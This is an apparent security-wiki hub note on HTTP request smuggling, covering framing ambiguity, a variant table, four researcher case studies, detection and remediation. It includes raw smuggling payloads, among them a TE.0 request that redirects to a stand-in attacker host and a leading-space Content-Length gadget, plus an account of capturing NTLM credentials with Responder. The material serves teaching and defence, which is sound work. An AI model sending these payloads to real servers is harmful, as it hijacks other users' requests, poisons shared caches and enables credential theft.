# HTTP-Request-Smuggling

HTTP request smuggling — also called an HTTP desync attack — abuses a disagreement between a front-end proxy and a back-end server about where one HTTP request ends and the next begins on a reused connection, so that attacker-controlled bytes are prepended onto somebody else's request.

> [!warning] Authorized use only
> Every technique in this module works by corrupting requests belonging to **other users of the target**. Even a single probe can log real customers out, deliver one user's response to another, wedge a connection pool, or poison a shared cache. Test only systems you own or have explicit written authorisation to test — authorisation that names request smuggling specifically — and agree a testing window and a cache-purge procedure with the operator beforehand.

---

## Overview

Almost every production web application is served through at least two HTTP implementations:

```text
Client ──HTTP/1.1 or h2──> Front-end ──pooled keep-alive HTTP/1.1──> Back-end
                        (CDN / WAF / LB / reverse proxy)          (application server)
```

The front-end multiplexes many clients' requests onto a small pool of persistent TCP connections to the back-end, because opening a connection per request would be ruinously slow. That optimisation carries an obligation: both implementations must agree, **byte for byte**, on where each request in the stream ends.

When they disagree, the surplus bytes — forwarded by one hop but not consumed by the other — stay in the back-end's socket buffer. The back-end's parser then reads them as the opening bytes of the *next* request it receives on that connection. Since that next request belongs to whichever client the front-end happens to route next, the attacker has injected content into a stranger's request. Hence "smuggling".

The consequences are out of all proportion to the size of the primitive:

- The WAF approved one request; the application executed a different one it never saw.
- The victim's `Cookie` and `Authorization` headers complete the attacker's smuggled request line.
- The response queue shifts by one, so every subsequent user on that connection receives somebody else's response.
- A smuggled response gets stored under a victim URL's cache key and served to everyone.

This is fundamentally a **parser-differential** bug, structurally identical to the ambiguity abused in [[HTTP-Host-Header-Attacks]]. Neither hop is necessarily "wrong" in isolation; the *disagreement* is the vulnerability, and an attacker who understands both parsers controls it.

---

## Root cause: two ways to specify body length

HTTP/1.1 offers two mutually exclusive mechanisms for declaring how long a request body is:

- **`Content-Length` (CL)** — an exact decimal byte count of the body.
- **`Transfer-Encoding: chunked` (TE)** — the body is a sequence of self-delimiting chunks, each preceded by its size in hexadecimal, terminated by a zero-length chunk followed by an empty trailer section (`0\r\n\r\n`).

The same body expressed both ways:

```http
POST /submit HTTP/1.1
Host: example.com
Content-Length: 11

hello world
```

```http
POST /submit HTTP/1.1
Host: example.com
Transfer-Encoding: chunked

b
hello world
0

```

`b` is hex for 11. Note that in the chunked form the terminating `0` chunk and its trailing empty line are part of the message — the `\r\n` bytes are load-bearing throughout this module, and any byte count you write must include them.

### What the specification requires

RFC 9112 §6.1 states that when a message is received with both a `Transfer-Encoding` and a `Content-Length` header field, "the Transfer-Encoding overrides the Content-Length", and adds that "an intermediary that chooses to forward the message MUST first remove the received Content-Length field and process the Transfer-Encoding prior to forwarding."

That second sentence is the one that matters most here. A front-end which forwards *both* headers untouched is already non-compliant — and it is that forwarded ambiguity, not the back-end's choice, which creates the attack surface. If the edge stripped `Content-Length` as required, there would be nothing for the back-end to disagree with.

Real implementations diverge in three ways, and each divergence is a variant:

1. Some honour `Content-Length` when both are present (contrary to the RFC).
2. Some honour `Transfer-Encoding` (per the RFC).
3. Some can be tricked into not *seeing* `Transfer-Encoding` at all through header obfuscation, and then fall back to `Content-Length`.

Pair any two hops that differ and the connection desynchronises.

---

## The CL.CL baseline

Before studying the exploitable variants, understand the case that is normally safe. If the front-end and the back-end both honour `Content-Length`, and there is exactly one unambiguous `Content-Length` value, both compute the same body boundary and no desync is possible. This is the control condition — the sanity check that proves your test harness, your connection reuse, and your byte counting all work before you conclude a target is vulnerable.

CL.CL is not *unconditionally* safe, though. It fails the moment the two hops can be made to read *different* `Content-Length` values:

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 11
Content-Length: 4

anything
```

RFC 9112 §6.3 requires a recipient to treat an invalid `Content-Length` as an unrecoverable error, with a narrow exception: it may proceed only when the field value parses as a comma-separated list, every value in the list is valid, and **all the values are the same** — in which case that single value is used. Conflicting values like `11` and `4` fall outside that exception and must be rejected.

Many deployed servers instead pick one silently. Some take the first occurrence, some the last, some the largest. If the front-end takes `11` and the back-end takes `4`, the trailing seven bytes become a smuggled prefix — a CL.CL desync, with the same consequences as CL.TE. The same argument applies to duplicate `Transfer-Encoding` headers, which is one of the obfuscation forms covered in [[TE.TE-Request-Smuggling]].

The practical lesson: **test duplicate framing headers even when chunked encoding appears to be unsupported**, and never assume a target is safe because it rejects `Transfer-Encoding`.

---

## Quick-reference: the variant table

Read every name as *front-end.back-end* — the first token is the header the front-end trusts, the second is the header the back-end trusts.

| Variant | Front-end trusts | Back-end trusts | Where the leftover comes from | Probe |
| --- | --- | --- | --- | --- |
| **CL.TE** | `Content-Length` | `Transfer-Encoding` | bytes the attacker places *after* the terminating `0` chunk | Send a body the front-end truncates mid-chunk; the back-end's chunked parser blocks waiting for the next chunk |
| **TE.CL** | `Transfer-Encoding` | `Content-Length` | the chunk *body* itself, unread past a deliberately short `Content-Length` | Send a chunked body the front-end ends early; the back-end blocks waiting for the rest of its declared `Content-Length` |
| **TE.TE** | either — until obfuscated | either — until obfuscated | whichever hop is blinded to the obfuscated header falls back to `Content-Length`, producing CL.TE or TE.CL | Fuzz `Transfer-Encoding` spellings, then run both probes above against each |
| **CL.CL** | `Content-Length` | `Content-Length` | only when duplicate/conflicting `Content-Length` values are resolved differently by each hop | Send two conflicting `Content-Length` headers and look for a differential |
| **CL.0** | `Content-Length` | (back-end ignores `Content-Length`, treats body as absent) | the whole declared body — the back-end never reads it, so it becomes a prefix immediately | Send a body-bearing request the back-end 0-length-treats; see [[Browser-Powered-Desync]] |
| **TE.0** | `Transfer-Encoding: chunked` | (back-end ignores `Transfer-Encoding`, treats body as absent) | the chunked body in full, unread by a back-end that never recognised the chunking at all | Send a chunked body; a back-end that silently drops to zero-length leaves the whole thing as a prefix |
| **H2.CL** | HTTP/2 DATA-frame length | `Content-Length` synthesised or forwarded during h2→h1 downgrade | mismatch between the real frame payload and an attacker-supplied `content-length` | Send an h2 request whose `content-length` disagrees with its DATA frames |
| **H2.TE** | HTTP/2 framing | `Transfer-Encoding: chunked` leaked through the downgrade | an h2 gateway forwards a `transfer-encoding` header RFC 9113 §8.2.2 forbids | Smuggle `transfer-encoding: chunked` as an h2 header field |
| **H2 request splitting** | HTTP/2 (length-prefixed, no CRLF framing) | HTTP/1.1 text after downgrade | a literal `\r\n` injected into a header value or pseudo-header survives serialisation to HTTP/1.1 | Inject CRLF into an h2 header value and look for a second request line |

The first four are covered by the per-variant notes below; the H2 family lives in [[HTTP-2-Desync-Attacks]].

---

## Notes in this module

| Note | What it covers |
| --- | --- |
| [[CL.TE-Request-Smuggling]] | Front-end trusts `Content-Length`, back-end trusts chunked encoding. Annotated payloads with exact byte counts, hop-by-hop walkthrough, the `GET /admin` control-bypass prefix, timing and differential confirmation. |
| [[TE.CL-Request-Smuggling]] | The mirror variant: front-end trusts chunked encoding, back-end trusts `Content-Length`. Smuggling a complete request inside a chunk body, the `GPOST` marker technique, and why its timing probe is riskier. |
| [[TE.TE-Request-Smuggling]] | Obfuscating `Transfer-Encoding` — leading whitespace, tabs, bare `\n`, duplicate headers, bogus codings — so exactly one hop stops recognising it, manufacturing a CL.TE or TE.CL differential on an otherwise-compliant stack. |
| [[HTTP-2-Desync-Attacks]] | How the h2-to-h1 downgrade performed by most CDNs re-creates the desync: H2.CL, H2.TE, header-value CRLF request splitting, downgrade desync and `h2c` upgrade smuggling. |
| [[HTTP-Parser-Inconsistencies]] | Parsing discrepancies beyond framing: pathname-trim ACL bypass across Node/Flask/Spring Boot/PHP-FPM, AWS WAF bypass via obsolete line folding, SSRF via invalid-pathname acceptance, and S3 cache poisoning via duplicate/control-byte-prefixed `Host` headers. |
| [[Parser-Differentials]] | The general root cause behind every note in this section, named explicitly, with a cross-reference table showing where the same interpretation mismatch recurs outside HTTP (YAML, URL parsing, path normalisation, JSON/XML). |
| [[Detecting-Request-Smuggling]] | The probing methodology end to end: baselining, timing probes, probe ordering and safety, differential-response confirmation, and the decision tree for identifying which variant you have. |
| [[Exploiting-Request-Smuggling]] | Turning a confirmed desync into impact — front-end control bypass, capturing other users' requests, response-queue poisoning, credential theft and cache poisoning. |
| [[Request-Smuggling-Tooling]] | Burp Repeater configuration (disabling `Content-Length` recalculation, single-connection tab groups), the HTTP Request Smuggler extension, `smuggler.py`, `h2csmuggler`, and raw-socket delivery with `openssl s_client` and `ncat`. |

Related notes elsewhere in this module folder:

| Note | Relationship |
| --- | --- |
| [[Web-Cache-Poisoning]] | The most durable outcome of a desync — a smuggled response stored under a victim URL's cache key. |
| [[Web-Cache-Deception]] | The cache-abuse sibling that needs no desync at all, driven by path-mapping confusion instead. |
| [[Request-Tunnelling]] | Reusing a desync primitive to send requests the front-end never inspects, including on connections that cannot be desynchronised classically. |
| [[Browser-Powered-Desync]] | Client-side and pause-based desync, where the victim's own browser supplies the malicious request rather than a shared back-end connection. |
| [[Web-Cache-Poisoning-via-Ambiguous-Requests]] | The host-header-driven route to the same cache-poisoning outcome. |
| [[CRLF-injection]] | The response-side counterpart: an injected line break splitting a message rather than desynchronising a connection. |
| [[Netlify-NextJS-Image-Optimizer-Chain]] | A worked case study of unkeyed-input SSRF/XSS chaining — [[Web-Cache-Poisoning]]'s general methodology applied to Netlify's Next.js image-optimizer stack. |

---

## Shared context: what makes a target testable

These conditions apply to every variant, so they are stated once here rather than repeated in each note.

- **Connection reuse is mandatory.** If the front-end opens a fresh back-end connection per request, there is no "next request" to contaminate. Confirm reuse before investing time — most CDNs and load balancers pool aggressively by default.
- **Two hops with different parsers.** A single monolithic server cannot disagree with itself. Fingerprint the chain: an extra hop you did not know about (a WAF in front of the CDN) frequently explains why a lab technique fails in production.
- **Byte-exact control over your request.** Every tool in the normal workflow "helpfully" recalculates `Content-Length` and normalises headers, which destroys these payloads. This is the single most common reason a valid attack appears not to work.
- **A baseline.** One clean request with recorded status, response length and latency. An anomaly is only recognisable against a known-good measurement.
- **One victim per successful smuggle.** A smuggled prefix is consumed exactly once. If a test works and then appears to stop, the connection was consumed or recycled — re-warm and re-send rather than concluding the finding was spurious.

---

## Case study: header-name mutation smuggles a CL.CL differential (Daniel Thatcher)

CL.CL — two hops that both honour `Content-Length` but resolve a *conflict* differently — is hard to probe safely, because a naive test that guesses wrong poisons a real user's connection on the first attempt: if the front-end reads the header your test mutated, your leftover byte lands at the head of a stranger's next request. Daniel Thatcher's *Practical HTTP Header Smuggling* (Intruder, Nov 2021) supplies both the mutation technique and an error-based way to probe it that never risks that outcome.

**The mutation.** Append junk characters after a space in a header *name*. A front-end that requires an exact match fails to recognise the mutated header at all and passes it through untouched; a back-end with looser name parsing still resolves it to the real header:

```text
X-My-Header: test          →   X-My-Header abcd: test
Content-Length: 27         →   Content-Length abcd: 27
X-Forwarded-For: z         →   X-Forwarded-For[0x0b]z     (vertical tab, no space needed)
```

**Detecting a mutation-CL.CL pair without corrupting a connection.** Since sending a bad value in the *wrong* hop's header just produces a harmless local error, the safe order is: (1) send an invalid value in the ordinary `Content-Length` and confirm at least one hop errors; (2) repeat with the mutated header name and confirm it *also* errors, proving some hop parses the mutated form too; (3) send a *valid* value in the mutated header and confirm the response matches baseline, proving the mutation did not just break the request outright; (4) compare the *error signatures* between the mutated and unmutated invalid-value requests — a difference means the two hops are reading different headers, i.e. a desync exists, all without ever sending a body-length mismatch that could smuggle a live prefix. Thatcher's write-up is explicit that naive CL.CL probing is close to a coin-flip between a harmless timeout and mangling a real user's next request, which is exactly the risk this ordering avoids.

**Findings.** Against **AWS API Gateway**, the space-plus-junk mutation on `X-Forwarded-For` bypassed IP allowlist restrictions — even a garbage value in the mutated header was enough, since the gateway's real IP-restriction logic never saw a recognisable `X-Forwarded-For` at all. A mutated `Host` header, combined with CloudFront in front honouring "AllViewer" forwarding, let an attacker overwrite arbitrary entries in a victim's CloudFront cache — the API Gateway served the API named in the *mutated* Host while the cache stored the response under the real one. Against **AWS Cognito**, the 0x0b control-byte variant on `X-Forwarded-For` reset the five-request rate limit on `ForgotPassword`/`ConfirmForgotPassword`. A Squid-in-front-of-Abyss lab reproduces the underlying CL.CL primitive directly: Squid honours only the unmutated `Content-Length` (33-byte body), Abyss honours the mutated one (0-byte body), and the 33 leftover bytes smuggle as a prefix — the specific pairing behind Amit Klein's Black Hat USA 2020 disclosure. **Cloudflare** was not exploitable in this research; it was among the front-ends that reject oddly-formatted header names outright, which is itself the correct defence.

**Tooling.** The detection and header-mutation-guessing logic was merged into James Kettle's **Param Miner** Burp extension (BApp Store); Turbo Intruder scripts for both CL.CL-driven `404` triggering and cache poisoning were published as gists alongside the write-up. See [[Request-Smuggling-Tooling]].

---

## Case study: CL.0-shaped desync across an Akamai + F5 chain (D3d and deadvolvo)

*From Akamai to F5 to NTLM... with love* (d3d, October 2023) demonstrates the CL.0 shape — front-end honours `Content-Length`, back-end treats the body as absent — chained specifically against Akamai edge nodes fronting F5 BIG-IP origins.

**The gadget.** A `Content-Length` header prefixed with a **leading space** — `" Content-Length: 27"` (from Burp's HTTP Request Smuggler extension, gadget `nameprefix1`). Akamai's edge does not normalise the malformed header name and treats the request body as zero-length; the F5 BIG-IP backend parses the malformed header anyway and reads the body — including the smuggled request it contains — as belonging to the *next* connection user.

```http
POST / HTTP/1.1
Host: redacted.tld
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Foo: bar
 Content-Length: 35

GET /robots.txt HTTP/1.1
Smuggle:
```

The trailing `Smuggle:` header is left open deliberately, so the next real request line on the connection is absorbed as its value rather than corrupting the smuggled request's own structure. Both **"Update Content-Length"** and **"Normalize HTTP/1 line endings"** must be disabled in Burp Repeater for the malformed header to survive; the author reports poisoning was not immediate and typically needed six or more sends in quick succession before the cache latched onto the smuggled response.

**Escalation to Host-header hijack.** Direct `Host` injection was rejected with `400` on most affected targets, but smuggling a request line carrying an **absolute-URI** past the F5 backend was not:

```http
 Content-Length: 42

GET http://example.com HTTP/1.1
Smuggle:
```

Against a bank's SSO portal, the backend honoured the absolute URI over the client's `Host` header, and the resulting redirect target — cached at the Akamai edge — could be flipped between the legitimate login path and an attacker-controlled domain and back, confirmed globally with repeated requests from independent vantage points as the cache entry expired and re-poisoned.

**Scope.** The author enumerated Akamai's edge ASN ranges and TLS-fingerprinted (`akamaiedge.net` SAN/CN harvesting) over 100,000 IPs to find customer hostnames behind the shared edge, then response-header-fingerprinted roughly 500 confirmed-vulnerable domains — about 85% were fronted by F5 BIG-IP, which is the specific vendor pairing that makes the desync exploitable end to end.

**The NTLM pivot.** While monitoring a custom (non-default) Burp Collaborator-style domain for redirected traffic — used specifically because banks on Akamai commonly blocklist stock `interact.sh`/Collaborator domains — the author noticed unsolicited `POST` requests carrying `Accept-Auth: badger,Wlid1.1,Bearer,Basic,NTLM,Digest,Kerberos,Negotiate,Nego2`, identifying them as Exchange/Outlook Autodiscover clients following the poisoned redirect and negotiating authentication against whatever server answers. Standing up **Responder** on the receiving host, using a `nip.io` hostname as the smuggled target so no domain registration was needed, captured NTLM credentials from Autodiscover clients after several hours — reproduced against a second, comparably-structured financial-sector target.

**Impact and disclosure.** The author reports global cache poisoning across roughly 1,000+ Akamai customer domains also running F5 BIG-IP, SSO login-portal hijacking, credential/session-token theft with no vulnerability required in the victim's own network, and NTLM credential capture via the Autodiscover chain; 20+ reports were filed against financial-sector targets and 13+ companies/100+ domains were remediated. Neither Akamai nor F5 paid a vendor bounty directly; payment came through individual customers' bug bounty programs. The author notes this is one of ten smuggling gadgets in their set, with some self-fuzzed and some described as variants of prior published work (crediting @albinowax and @defparam), and withheld one additional gadget pending patching at publication time.

---

## Case study: request splitting via nginx's decode-then-forward `$uri` (Sergey Bobrov)

Sergey Bobrov's *HTTP Request Splitting vulnerabilities exploitation* (offzone.moscow, 2023) is this hub's primary source for a distinct nginx-specific splitting mechanism, exploited through nginx's `$uri`/`$document_uri` variables in `proxy_pass` or `return` directives: nginx **percent-decodes** the request URI into `$uri` before re-emitting it, so a CR/LF sequence submitted percent-encoded survives the decode and becomes a literal line break in the request nginx constructs for the upstream — splitting one client request into two on the wire between nginx and its backend.

> [!warning] Primary source is unreachable — link rot, not a missing citation
> The talk's original PDF, hosted at `offzone.moscow/upload/iblock/11a/sagouc86idiapdb8f29w41yaupqv6fwv.pdf`, returns a client error on direct fetch and could not be retrieved for this note. The technical description above and below is reconstructed from PortSwigger's own follow-up research into the same nginx `$uri` decode-then-forward mechanism (which explicitly credits Bobrov's prior work as the origin of this technique) rather than from Bobrov's original slides directly. Treat the specific payload byte sequences in Bobrov's talk as **not independently verified** by this note; the root cause and the remediation below are corroborated by PortSwigger's follow-up and by nginx's own directive documentation, and can be relied on, but a reader attempting to reproduce Bobrov's exact case studies should locate the original talk (video or an archived slide deck) rather than trust a payload transcribed secondhand.

**Root cause, as corroborated.** nginx configurations that build an outbound request or response from `$uri` or `$document_uri` — most commonly inside `proxy_pass` with a URI component, or a `return` directive constructing a redirect — receive the **decoded** path. A request-line CR/LF submitted as `%0d%0a` (or an equivalent encoding nginx decodes but does not reject as a control character) passes nginx's own request-line validation as encoded bytes, is decoded into `$uri`, and is then written back out as literal bytes into the next request or header nginx generates, splitting it.

**Remediation, as corroborated.** Avoid `$uri`/`$document_uri` in `proxy_pass` and `return` directives where the value could contain attacker-controlled control characters — prefer `$request_uri` (the raw, un-decoded original) where forwarding the literal client bytes is intended, and validate any regex-capture variable used in a directive to explicitly exclude CR/LF and other control bytes. Where the deployment fronts an HTTP/1.1 upstream, treat every OpenResty/Tengine or nginx configuration using `$uri`-in-directive patterns as worth auditing, and prefer HTTP/2 to the upstream where the stack supports it, removing the text-based splitting surface entirely (see [[HTTP-2-Desync-Attacks]] for why h2 closes this class structurally — while introducing its own downgrade-specific variants).

This is a genuinely different splitting mechanism from the h2-downgrade CRLF injection covered in [[HTTP-2-Desync-Attacks]] — there the CRLF survives an HTTP/2-to-HTTP/1.1 re-serialisation step; here it survives an nginx URL-decode step, entirely within HTTP/1.1.

---

## Case study: TE.0 — the variant the taxonomy was missing (Arnolfo, Gregorio, @_medusa_1_)

CL.0 (a front-end that trusts `Content-Length` paired with a back-end that treats the body as absent) had been a named variant for years before Paolo Arnolfo, Guillermo Gregorio and @\_medusa\_1\_ asked, in *Unveiling TE.0 HTTP Request Smuggling* (Bugcrowd, July 2024), why there was no chunked-encoding equivalent. **TE.0** is exactly that: the front-end honours `Transfer-Encoding: chunked`, and the back-end ignores it entirely, leaving the whole chunked body — the smuggled request included — sitting unread at the front of the connection as a prefix for whoever the front-end routes there next.

```http
OPTIONS / HTTP/1.1
Host: vulnerable-website.com
Accept: */*
User-Agent: Mozilla/5.0
Connection: keep-alive
Transfer-Encoding: chunked

50
GET / HTTP/1.1
Host: collaborator.attacker.example
x: X

0

```

Practical constraints the authors document from getting this to work reliably: the chunk-size line must be **hexadecimal**, per RFC 9112 — a decimal chunk size is simply invalid and the back-end will not parse it as intended; the terminating `0` chunk must be followed by **two** blank lines, not one; the client tool's automatic `Content-Length` insertion must be disabled entirely (this is a chunked-only payload — a client-added `Content-Length` reintroduces a different, unintended variant); and — the detail that cost the most debugging time in the original research — the method mattered: their working proof-of-concept fired only with `OPTIONS`, failing with both `GET` and `POST` against the same target.

**Affected component.** The **Google Cloud Platform HTTP(S) Load Balancer**, identifiable in the wild by a `Via: 1.1 google` response header, and specifically only when configured to negotiate HTTP/1.1 rather than HTTP/2 to the backend — a configuration the authors found still common at scale. Anything sitting behind a vulnerable balancer inherits the desync, including **Identity-Aware Proxy (IAP)**, Google's zero-trust access-control layer, identifiable by its `Invalid IAP credentials: empty token` rejection message. Smuggling past IAP is a direct authorization-control bypass: IAP is the thing enforcing authentication ahead of the application, and a desync at the load balancer in front of it defeats that control without any interaction from a real user.

**Demonstrated impact.** Against a major bank's API, the technique redirected live users to an attacker-controlled collaborator server by repeating the poisoning request via Intruder with null payloads — the authors characterise the result as mass, zero-click account-adjacent takeover via leaked session tokens. Across bug-bounty scopes generally, the authors report the affected-host population in the thousands, discovered by combining their own scope-harvesting tool (`bbscope`) with subdomain enumeration, because — as they note — local differential-testing tools like `http-garden` cannot reach a proprietary managed cloud load balancer, so testing at bug-bounty scale was the only way to find live instances.

**The Bugcrowd write-up does not reference a CVE or a Google security bulletin, and none could be located for this finding** — this note therefore cites the researchers' own bug-bounty disclosure account (reported 2024-04-22/23, initially closed as not reproducible, reopened 2024-05-02 once Google confirmed a fix already existed from an unrelated customer report) as the primary source, rather than a vendor advisory.

---

## Impact

| Outcome | Mechanism | Severity driver |
| --- | --- | --- |
| Front-end security control bypass | The proxy inspected and authorised its view of the request; the back-end executed the smuggled portion it never saw | WAF rules, path allowlists and edge authentication become advisory rather than enforcing |
| Capturing other users' requests | An oversized smuggled `Content-Length` absorbs the next client's request line and headers into the attacker's request body | Session cookies, `Authorization` headers and CSRF tokens read verbatim |
| Response-queue poisoning | One extra queued response shifts the request/response pairing by one for every subsequent user on that connection | Sustained cross-user data disclosure until the pool recycles |
| Session and credential theft | Response capture combined with a forced re-authentication flow | Full account takeover of arbitrary users, including administrators |
| Web cache poisoning | The smuggled response is stored under a victim URL's cache key | Persistent XSS or redirect served to every visitor until the entry expires |
| Reflected-XSS mass delivery | A smuggled request forces the next visitor's response to reflect attacker markup, including via headers the attacker cannot normally set | Turns an unexploitable [[Cross-Site-Scripting(XSS)]] sink into a one-shot delivery mechanism |
| Reaching internal-only routes | Smuggled requests bypass edge routing rules and reach paths the front-end guards | Overlaps with [[Server-Side-Request-Forgery]] in the internal surface it exposes |
| Denial of service | Corrupted requests return `400`/`405` to real users; blocked back-end reads hold pooled connections open | Availability damage arises from *probing*, not just from exploitation |

---

## Detection

Defender-side detection of smuggling rests on one idea: **the two hops' views of the traffic must reconcile, and under an active desync they do not.** Per-variant log signatures are in the individual notes; the class-level controls are:

- **Reconcile per-connection request counts between hops.** Instrument the front-end and the back-end to log a request counter per pooled connection and compare. A back-end that handled *n+1* logical requests on a connection the front-end sent *n* over is the highest-fidelity indicator available, and it detects every variant including the HTTP/2 family.
- **Stamp a request ID at the edge and require it downstream.** A smuggled request never passes through the front-end's header-injection stage, so it arrives with **no request ID**. A back-end log line with no correlating front-end line — the "request with no matching client" — is conclusive.
- **Alert on ambiguous framing at the edge.** Any request carrying both `Content-Length` and `Transfer-Encoding`, duplicate instances of either, an obfuscated `Transfer-Encoding` spelling, a non-hex chunk size, or bytes remaining after the `0\r\n\r\n` terminator. Legitimate clients produce none of these.
- **Watch for desynchronised response pairing.** Authenticated users receiving responses for paths they never requested, or clusters of `400`/`405` errors attributed to well-behaved sessions, all sourced from the front-end's IP.
- **Look for implausible identity pairings.** A smuggled request inherits the connection's context, so it is logged with the front-end's address alongside a victim's cookies and an attacker-shaped path.
- **Baseline per-endpoint latency.** The timing probes used to find these bugs deliberately stall a hop until its read timeout; a sudden 5–10 s spike on an endpoint whose median is under 100 ms is the signature of active probing.
- **Flag malformed method tokens.** `GPOST`, `SMUGGLED` or any method that is visibly the tail of a previous request body.
- **Alert on unexpected `Upgrade: h2c`** reaching a proxy that should not offer cleartext HTTP/2 upgrade to untrusted clients.

---

## Remediation

Fix the ambiguity, not the payload. Signature-blocking specific smuggled strings accomplishes nothing, because the attacker chooses the string.

1. **Reject ambiguous requests at the first hop.** Any request presenting both `Content-Length` and `Transfer-Encoding`, duplicate or conflicting instances of either, or a malformed framing header gets `400 Bad Request` and the connection is closed. Do not attempt to infer intent — inference is what produces the differential. This one control eliminates CL.TE, TE.CL, TE.TE and CL.CL together.
2. **Normalise before forwarding.** RFC 9112 §6.1 obliges a forwarding intermediary to remove `Content-Length` and process `Transfer-Encoding` first. Go further: have the front-end fully de-chunk the body and emit a single, accurate `Content-Length` downstream, so the back-end has nothing left to disagree about.
3. **Use HTTP/2 end to end.** HTTP/2's length-prefixed binary framing removes the CL/TE choice entirely, and RFC 9113 §8.2.2 forbids `Transfer-Encoding` outright. The desync surface only exists where a hop downgrades to HTTP/1.1; where the downgrade is unavoidable, treat that layer as a hostile trust boundary and re-validate everything crossing it.
4. **Parse framing headers strictly.** Exact, case-insensitive token matching against a known transfer-coding list — never a substring search for `chunked`. Enforce RFC 9112 §5.1 message syntax: no whitespace before the colon, no obsolete line folding, `\r\n` only as a line terminator, and a bare `\n` treated as a fatal error.
5. **Strip client-supplied hop-by-hop and framing headers at the trust boundary.** A client's `Transfer-Encoding`, `Content-Length`, `Connection` and `Upgrade` must never cross a downgrade or proxy boundary unexamined.
6. **Disable back-end connection reuse**, or bind each pooled connection to a single downstream request. This does not remove the parser differential, but it removes the cross-user blast radius: a leftover prefix can then only ever contaminate the attacker's own follow-up.
7. **Close the connection on any framing anomaly.** On an invalid chunk size, trailing bytes after the terminating chunk, an under-delivered body or a length mismatch, tear the connection down rather than resetting the parser — a reset parser is exactly what leaves the leftover addressable.
8. **Unify the parser pairing.** Most real-world smuggling bugs are properties of a *pairing* (one project's proxy in front of another project's app server), not of either product alone. Where you cannot run the same implementation on both hops, unify the RFC compliance mode, record the pairing in the finding, and regression-test it after every upgrade on either side.
9. **Patch gateways promptly and track advisories for your specific stack.** The HTTP/2 desync classes in particular were disclosed against named proxy and CDN implementations and fixed by vendor patches; monitor the advisories for the exact products in your chain rather than relying on a generic posture.

---

## References

- [PortSwigger Web Security Academy — HTTP request smuggling](https://portswigger.net/web-security/request-smuggling)
- [PortSwigger Web Security Academy — Finding HTTP request smuggling vulnerabilities](https://portswigger.net/web-security/request-smuggling/finding)
- [PortSwigger Web Security Academy — Exploiting HTTP request smuggling vulnerabilities](https://portswigger.net/web-security/request-smuggling/exploiting)
- [PortSwigger Web Security Academy — Advanced request smuggling and HTTP/2-exclusive vulnerabilities](https://portswigger.net/web-security/request-smuggling/advanced)
- [PortSwigger Research — James Kettle, "HTTP Desync Attacks: Request Smuggling Reborn" (2019)](https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn)
- [PortSwigger Research — James Kettle, "HTTP/2: The Sequel is Always Worse" (2021)](https://portswigger.net/research/http2)
- [Daniel Thatcher (Intruder) — Practical HTTP Header Smuggling](https://www.intruder.io/research/practical-http-header-smuggling) (2021)
- [d3d and deadvolvo — From Akamai to F5 to NTLM... with love](https://malicious.group/from-akamai-to-f5-to-ntlm/) (2023)
- Sergey Bobrov — *HTTP Request Splitting vulnerabilities exploitation* (offzone.moscow, 2023) — original PDF link is dead; see the case-study note above for the corroborating PortSwigger source
- [Paolo Arnolfo, Guillermo Gregorio, @\_medusa\_1\_ (Bugcrowd) — Unveiling TE.0 HTTP Request Smuggling](https://www.bugcrowd.com/blog/unveiling-te-0-http-request-smuggling-discovering-a-critical-vulnerability-in-thousands-of-google-cloud-websites/) (2024)
- [RFC 9112 — HTTP/1.1 message syntax and framing](https://www.rfc-editor.org/rfc/rfc9112)
- [RFC 9113 — HTTP/2](https://www.rfc-editor.org/rfc/rfc9113)
- [CWE-444 — Inconsistent Interpretation of HTTP Requests](https://cwe.mitre.org/data/definitions/444.html)
- [OWASP WSTG — Testing for HTTP Splitting/Smuggling (WSTG-INPV-15)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/15-Testing_for_HTTP_Splitting_Smuggling)

---

## Related

- [[CL.TE-Request-Smuggling]] — front-end trusts `Content-Length`, back-end trusts chunked encoding.
- [[TE.CL-Request-Smuggling]] — front-end trusts chunked encoding, back-end trusts `Content-Length`.
- [[TE.TE-Request-Smuggling]] — obfuscating `Transfer-Encoding` to manufacture one of the above.
- [[HTTP-2-Desync-Attacks]] — H2.CL, H2.TE, CRLF request splitting and `h2c` upgrade smuggling.
- [[Detecting-Request-Smuggling]] — baselining, timing probes and the variant decision tree.
- [[Exploiting-Request-Smuggling]] — control bypass, request capture and response-queue poisoning.
- [[Request-Smuggling-Tooling]] — Burp setup, `smuggler.py`, `h2csmuggler` and raw-socket delivery.
- [[Web-Cache-Poisoning]] — persisting a smuggled response under a victim URL's cache key.
- [[Web-Cache-Deception]] — cache abuse through path-mapping confusion rather than desync.
- [[Request-Tunnelling]] — sending requests the front-end never inspects over a tunnelled connection.
- [[Browser-Powered-Desync]] — client-side and pause-based desync driven by the victim's own browser.
- [[Web-Cache-Poisoning-via-Ambiguous-Requests]] — the host-header route to the same cache outcome.
- [[CRLF-injection]] — the response-side counterpart of message splitting.
- [[HTTP-Host-Header-Attacks]] — sibling parser-differential family with the same ambiguity root cause.
- [[Server-Side-Request-Forgery]] — smuggled requests can reach internal-only routes the front-end guards.
- [[Cross-Site-Scripting(XSS)]] — smuggling can deliver reflected XSS that is otherwise unreachable.
- [[Session-Management/Session-Management|Session Management]] — response-queue poisoning leads directly to session and credential capture.
- [[Burp-Suite]] — Repeater tab groups, single-connection sequencing and the smuggler extension.
- [[HTTP-2-Protocol-Fundamentals]] — the binary framing layer, frame types and structural message-length rules the H2.CL/H2.TE table entries above assume.
